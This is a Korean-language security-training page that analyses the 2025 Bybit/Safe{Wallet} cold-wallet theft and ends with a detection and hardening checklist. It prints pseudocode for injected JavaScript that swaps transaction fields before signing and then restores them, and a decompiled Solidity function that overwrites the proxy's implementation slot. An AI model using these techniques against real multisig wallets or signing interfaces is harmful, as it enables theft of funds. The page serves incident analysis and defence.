# <span class="translation-source-anchor" id="web3-signing-workflow-compromise--safe-delegatecall-proxy-takeover"></span>Web3 서명 워크플로 침해 및 Safe delegatecall 프록시 탈취

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

콜드월렛 탈취 공격은 **Safe{Wallet} 웹 UI의 공급망 침해**와 **프록시의 구현 포인터(slot 0)를 덮어쓰는 온체인 delegatecall 원시 기능**을 결합했습니다. 핵심 요점은 다음과 같습니다.

- dApp이 서명 경로에 코드를 주입할 수 있다면, 서명자가 공격자가 선택한 필드에 대해 유효한 **EIP-712 서명**을 생성하게 한 뒤 UI 데이터를 원래대로 복구해 다른 서명자들이 알아차리지 못하게 할 수 있습니다.<sup>[[1]](#references)[[3]](#references)[[4]](#references)</sup>
- Safe 프록시는 `masterCopy`(구현체)를 **스토리지 슬롯 0**에 저장합니다. 슬롯 0에 쓰기 작업을 수행하는 컨트랙트로 delegatecall을 하면 사실상 Safe가 공격자 로직으로 “업그레이드”되어 지갑을 완전히 제어할 수 있게 됩니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="off-chain-targeted-signing-mutation-in-safewallet"></span>오프체인: Safe{Wallet}에서의 표적 서명 변조

변조된 Safe 번들(`_app-*.js`)은 특정 Safe 및 서명자 주소만 선택적으로 공격했습니다. 주입된 로직은 서명 호출 직전에 실행되었습니다.<sup>[[1]](#references)[[3]](#references)</sup>

```javascript
// Pseudocode of the malicious flow
orig = structuredClone(tx.data);
if (isVictimSafe && isVictimSigner && tx.data.operation === 0) {
  tx.data.to = attackerContract;
  tx.data.data = "0xa9059cbb...";      // ERC-20 transfer selector
  tx.data.operation = 1;                 // delegatecall
  tx.data.value = 0;
  tx.data.safeTxGas = 45746;
  const sig = await sdk.signTransaction(tx, safeVersion);
  sig.data = orig;                       // restore original before submission
  tx.data = orig;
  return sig;
}
```

### <span class="translation-source-anchor" id="attack-properties"></span>공격의 특성
- **컨텍스트 기반 제한**: 피해자 Safe 및 서명자의 하드코딩된 허용 목록으로 불필요한 활동을 방지하고 탐지 가능성을 낮췄습니다.<sup>[[1]](#references)[[3]](#references)</sup>
- **막판 변조**: `to`, `data`, `operation`, gas 필드를 `signTransaction` 직전에 덮어쓴 뒤 다시 되돌렸습니다. 따라서 UI의 제안 페이로드는 무해해 보였지만 서명은 공격자 페이로드와 일치했습니다.<sup>[[3]](#references)</sup>
- **EIP-712의 불투명성**: 지갑은 구조화된 데이터를 표시했지만 중첩 calldata를 디코딩하거나 `operation = delegatecall`을 강조 표시하지 않았으므로, 변조된 메시지는 사실상 내용을 모른 채 서명되었습니다.<sup>[[3]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="gateway-validation-relevance"></span>게이트웨이 검증의 중요성
Safe 제안은 **Safe Client Gateway**에 제출됩니다.<sup>[[5]](#references)</sup> 강화된 검사가 도입되기 전에는 UI가 서명 후 필드를 다시 쓴 경우, `safeTxHash`/서명이 JSON 본문과 다른 필드에 대응하더라도 게이트웨이가 제안을 수락할 수 있었습니다. 사고 이후 게이트웨이는 해시/서명이 제출된 트랜잭션과 일치하지 않는 제안을 거부합니다.<sup>[[3]](#references)</sup> 서명 오케스트레이션 API에도 유사한 서버 측 해시 검증을 적용해야 합니다.

### <span class="translation-source-anchor" id="2025-bybitsafe-incident-highlights"></span>2025년 Bybit/Safe 사고의 주요 내용
- 2025년 2월 21일 Bybit 콜드월렛에서 약 401k ETH가 탈취된 사건에도 동일한 패턴이 재사용되었습니다. 침해된 Safe S3 번들은 Bybit 서명자에게만 작동했으며, `operation=0`을 `1`로 바꾸고 `to`를 슬롯 0에 쓰기 작업을 수행하는 사전 배포된 공격자 컨트랙트로 지정했습니다.<sup>[[1]](#references)[[3]](#references)</sup>
- Wayback에 캐시된 `_app-52c9031bfa03da47.js`에는 Bybit의 Safe(`0x1db9…cf4`)와 서명자 주소를 기준으로 로직이 작동한 뒤 실행 2분 후 깨끗한 번들로 즉시 되돌아가는 모습이 담겨 있어, “변조 → 서명 → 복구” 수법과 일치합니다.<sup>[[1]](#references)[[2]](#references)</sup>
- 악성 컨트랙트(예: `0x9622…c7242`)에는 간단한 `sweepETH/sweepERC20` 함수와 구현 슬롯에 쓰기 작업을 수행하는 `transfer(address,uint256)` 함수가 포함되어 있었습니다. `execTransaction(..., operation=1, to=contract, data=transfer(newImpl,0))`의 실행으로 프록시 구현체가 변경되고 완전한 제어 권한이 넘어갔습니다.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="on-chain-delegatecall-proxy-takeover-via-slot-collision"></span>온체인: 슬롯 충돌을 이용한 delegatecall 프록시 탈취

Safe 프록시는 `masterCopy`를 **스토리지 슬롯 0**에 보관하고 모든 로직을 해당 구현체에 위임합니다. Safe는 **`operation = 1` (delegatecall)** 을 지원하므로, 서명된 트랜잭션은 임의의 컨트랙트를 지정해 해당 코드를 프록시의 스토리지 컨텍스트에서 실행할 수 있습니다.<sup>[[3]](#references)</sup>

공격자 컨트랙트는 ERC-20의 `transfer(address,uint256)`를 흉내 냈지만, 실제로는 `_to`를 슬롯 0에 기록했습니다.<sup>[[1]](#references)[[3]](#references)</sup>

```solidity
// Decompiler view (storage slot 0 write)
uint256 stor0; // slot 0
function transfer(address _to, uint256 _value) external {
    stor0 = uint256(uint160(_to));
}
```

실행 경로:<sup>[[1]](#references)[[3]](#references)</sup>
1. 피해자는 `execTransaction`에서 `operation = delegatecall`, `to = attackerContract`, `data = transfer(newImpl, 0)`를 설정해 서명합니다.
2. Safe masterCopy는 이러한 매개변수에 대한 서명을 검증합니다.
3. 프록시는 `attackerContract`로 delegatecall을 수행하고, `transfer` 본문은 슬롯 0에 값을 씁니다.
4. 이제 슬롯 0(`masterCopy`)은 공격자가 제어하는 로직을 가리킵니다 → **지갑 전체 탈취 및 자금 유출**.

### <span class="translation-source-anchor" id="guard--version-notes-post-incident-hardening"></span>가드 및 버전 관련 참고 사항(사고 이후의 보안 강화)
- 트랜잭션 가드는 Safe v1.3.0에서 도입되었으며 실행 전에 모든 `execTransaction` 매개변수를 검사할 수 있습니다. 가드는 `delegatecall`을 거부하거나 대상 및 calldata에 정책을 적용할 수 있습니다. Bybit은 이 후크가 도입되기 전 버전인 v1.1.1을 사용했습니다.<sup>[[2]](#references)[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hardening-checklist"></span>탐지 및 보안 강화 체크리스트

- **UI 무결성**: JS 에셋/SRI를 고정하고, 번들 변경 사항을 모니터링하며, 서명 UI를 신뢰 경계의 일부로 취급합니다.
- **서명 시 검증**: **EIP-712 명확한 서명 표시**를 지원하는 하드웨어 지갑을 사용하고, `operation`을 명시적으로 표시하며 중첩된 calldata를 디코딩합니다. 정책상 허용되지 않는 한 `operation = 1`일 때는 서명을 거부합니다.<sup>[[3]](#references)</sup>
- **서버 측 해시 검사**: 제안된 트랜잭션을 중계하는 게이트웨이/서비스는 `safeTxHash`를 다시 계산하고 서명이 제출된 필드와 일치하는지 검증해야 합니다.<sup>[[3]](#references)</sup>
- **정책/허용 목록**: `to`, 셀렉터, 자산 유형에 대한 사전 검사 규칙을 적용하고, 검증된 흐름을 제외한 delegatecall은 금지합니다. 완전히 서명된 트랜잭션을 브로드캐스트하기 전에 내부 정책 서비스를 거치도록 합니다.
- **컨트랙트 설계**: 엄격히 필요한 경우가 아니라면 멀티시그/재무 지갑에서 임의의 delegatecall을 허용하지 않습니다. 구현 포인터는 업그레이드 수단으로 간주해야 합니다. 명시적인 접근 제어로 보호하고 delegatecall 대상/셀렉터를 가드해야 하며, 포인터를 다른 슬롯으로 옮기는 것만으로는 완전한 방어가 되지 않습니다.<sup>[[3]](#references)[[6]](#references)</sup>
- **모니터링**: 재무 자금을 보유한 지갑의 delegatecall 실행과 일반적인 `call` 패턴에서 `operation`을 변경하는 제안에 대해 경고를 설정합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [AnChain.AI의 Bybit Safe 익스플로잇 포렌식 분석](https://www.anchain.ai/blog/bybit)
- [2] [Zero Hour Technology의 Safe 번들 침해 분석](https://www.panewslab.com/en/articles/7r34t0qk9a15)
- [3] [Bybit 해킹 심층 기술 분석(NCC Group)](https://www.nccgroup.com/research-blog/in-depth-technical-analysis-of-the-bybit-hack/)
- [4] [EIP-712](https://eips.ethereum.org/EIPS/eip-712)
- [5] [safe-client-gateway(GitHub)](https://github.com/safe-global/safe-client-gateway)
- [6] [Safe 스마트 계정 v1.3.0 변경 기록(GitHub)](https://github.com/safe-fndn/safe-smart-account/blob/main/CHANGELOG.md)

{{#include ../../banners/hacktricks-training.md}}
